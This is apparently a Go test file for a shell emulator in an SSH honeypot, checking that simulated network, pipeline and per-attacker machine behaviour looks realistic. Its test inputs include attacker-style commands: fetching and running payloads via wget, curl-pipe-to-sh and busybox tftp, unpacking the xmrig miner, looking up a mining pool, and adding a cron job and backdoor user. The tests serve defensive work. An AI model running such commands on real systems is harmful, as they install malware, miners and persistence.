package shell

import (
	"net/netip"
	"slices"
	"strings"
	"testing"
	"time"
)

func TestNetwork(t *testing.T) {
	t.Parallel()
	for _, tt := range []struct{ script, want string }{
		// Downloads work and stay the same.
		{"cd /tmp; wget -q http://45.9.148.1/bins/x86_64 && chmod +x x86_64 && file x86_64 | cut -d, -f1; echo $?", "x86_64: ELF 64-bit LSB executable\n0\n"},
		{"cd /tmp; curl -s -o a http://a.net/arm7; curl -s http://a.net/arm7 -o b; cmp a b && echo same; chmod +x a; ./a", "same\nbash: line 1: ./a: cannot execute binary file: Exec format error\n"},
		{"curl -fsSL http://a.net/i.sh | head -1 | cut -c1-7; curl -fsSL http://a.net/i.sh | cmp - <(curl -s http://a.net/i.sh) && echo same; cmp -s <(curl -s http://a.net/i.sh) <(curl -s http://a.net/j.sh) || echo differs", "#!/bin/\nsame\ndiffers\n"},
		{"curl -fsSL http://a.net/i.sh | sh; echo $?; wget -qO- http://a.net/i.sh | bash; echo $?", "0\n0\n"},
		{"cd /tmp; wget -q http://a.net/xmrig-6.21.0-linux-x64.tar.gz; tar tzf xmrig-6.21.0-linux-x64.tar.gz; tar xzf xmrig-6.21.0-linux-x64.tar.gz && ls xmrig-6.21.0-linux-x64",
			"xmrig-6.21.0-linux-x64/\nxmrig-6.21.0-linux-x64/xmrig\nxmrig-6.21.0-linux-x64/config.json\nconfig.json\nxmrig\n"},
		{"cd /tmp; busybox wget http://1.2.4.8/a.sh -O- 2>/dev/null | tail -c 1 | wc -l; busybox tftp -g -r mips 1.2.4.8; ls -A | grep mips", "1\nmips\n"},
		{"cd /tmp; wget http://a.net/x 2>&1 | grep -c 'x.* saved \\[[0-9]*/[0-9]*\\]'; wget -q http://a.net/x; ls x*", "1\nx\nx.1\n"},
		{"curl -s -o /dev/null -w '%{http_code}\\n' -L https://google.com; curl -sI http://a.net | head -1", "200\nHTTP/1.1 200 OK\r\n"},
		// The rest of the network is consistent with that.
		{"a=$(dig +short pool.minexmr.com); b=$(host pool.minexmr.com | cut -d' ' -f4); [ -n \"$a\" ] && [ $a = $b ] && nslookup pool.minexmr.com | grep -c $a", "1\n"},
		{"ping -c 1 8.8.8.8 | grep -c '0% packet loss'; ping -c1 no.such.invalid", "1\nping: no.such.invalid: Name or service not known\n"},
		{"curl -s http://no.such.invalid/x; echo $?; wget http://localhost/ 2>&1 | tail -1", "6\nConnecting to localhost (localhost)|127.0.0.1|:80... failed: Connection refused.\n"},
		{"curl -s ifconfig.me; echo; curl -s https://api.ipify.org; echo; wget -qO- ipinfo.io/ip", "198.51.99.7\n198.51.99.7\n198.51.99.7"},
		{"apt-get update | tail -1; git clone -q https://github.com/a/tool 2>/dev/null; ls tool", "Reading package lists...\nLICENSE\nREADME.md\n"},
	} {
		t.Run(tt.script, func(t *testing.T) {
			t.Parallel()
			if got, _ := run(t, newSession("root"), tt.script, ""); got != tt.want {
				t.Errorf("got  %q\nwant %q", got, tt.want)
			}
		})
	}
}

func TestDownloadsAreReported(t *testing.T) {
	t.Parallel()
	s := newSession("root")
	var urls []string
	s.Downloaded = func(url string) { urls = append(urls, url) }
	run(t, s, "wget -q a.net/1; curl -s https://b.net:8443/2?x=y; curl -s http://10.0.0.9/3", "")
	if want := []string{"http://a.net/1", "https://b.net:8443/2?x=y"}; !slices.Equal(urls, want) {
		t.Errorf("got %q, want %q", urls, want)
	}
}

func TestPipelines(t *testing.T) {
	t.Parallel()
	for _, tt := range []struct{ script, want string }{
		{"head -c 3000000 /dev/zero | wc -c", "3000000\n"},
		{"dd if=/dev/zero bs=1M count=5 2>/dev/null | md5sum", "5f363e0e58a95f06cbe9bbc662c5dfb6  -\n"},
		{"yes | head -1", "y\n"},
		{"yes | true; echo done", "done\n"},
		{"cat /dev/zero | head -c 5 | wc -c", "5\n"},
		{"for i in 1 2 3; do echo $i; done | while read x; do echo \"<$x>\"; done", "<1>\n<2>\n<3>\n"},
		{"echo a | (sleep 0.1; cat) | tr a b", "b\n"},
		{"false | true; echo $?; true | false; echo $?", "0\n1\n"},
		{"x=1; echo 2 | read x; echo $x", "1\n"},
		{"ls /nonexistent |& wc -l", "1\n"},
		{"x=$(yes | head -c 50000); echo ${#x}", "49999\n"},
	} {
		t.Run(tt.script, func(t *testing.T) {
			t.Parallel()
			start := time.Now()
			if got, _ := run(t, newSession("root"), tt.script, ""); got != tt.want {
				t.Errorf("got  %q\nwant %q", got, tt.want)
			}
			if took := time.Since(start); took > 8*time.Second {
				t.Errorf("took %v", took)
			}
		})
	}
}

func TestVisitsShareAMachine(t *testing.T) {
	t.Parallel()
	h := NewHost("web01", Installation{}, map[string]string{"root": "123456"})
	server, mine, other := netip.MustParseAddrPort("198.51.100.7:22"), netip.MustParseAddrPort("192.0.2.1:1"), netip.MustParseAddrPort("192.0.2.2:1")
	visit := func(from netip.AddrPort, script string) string {
		s := h.NewSession("root", "password", from, server, func(string, bool) {})
		defer s.Close()
		out, _ := run(t, s, script, "")
		return out
	}
	visit(mine, "echo 1 > /root/a; echo '* * * * * /tmp/x' | crontab -; useradd -m -p '"+hashPassword("6", "secret", "ab")+"' bob")
	if got := visit(mine, "cat a; crontab -l; last | grep -c '^root'; grep -c 'Accepted password' /var/log/auth.log"); got != "1\n* * * * * /tmp/x\n0\n2\n" {
		t.Errorf("second visit: %q", got)
	}
	if got := visit(other, "cat a"); !strings.Contains(got, "No such file") {
		t.Errorf("another attacker sees the file: %q", got)
	}
	third := netip.MustParseAddr("192.0.2.3")
	if h.CheckPassword(third, "bob", "wrong") || !h.CheckPassword(third, "bob", "secret") {
		t.Error("the account that was added does not work")
	}
	if got := visit(netip.AddrPortFrom(third, 1), "cat a"); got != "1\n" {
		t.Errorf("not on the machine whose password it knew: %q", got)
	}
	if h.CheckPassword(other.Addr(), "root", "wrong") || !h.CheckPassword(other.Addr(), "root", "123456") {
		t.Error("configured account does not work")
	}
}

func TestMachinesAreLimited(t *testing.T) {
	t.Parallel()
	h := NewHost("web01", Installation{}, nil)
	for i := range maxMachines + 50 {
		ip := netip.AddrFrom4([4]byte{100, 1, byte(i >> 8), byte(i)})
		h.NewSession("root", "password", netip.AddrPortFrom(ip, 1), netip.MustParseAddrPort("198.51.100.7:22"), func(string, bool) {}).Close()
	}
	if len(h.machines) > maxMachines {
		t.Errorf("%d machines are kept", len(h.machines))
	}
}
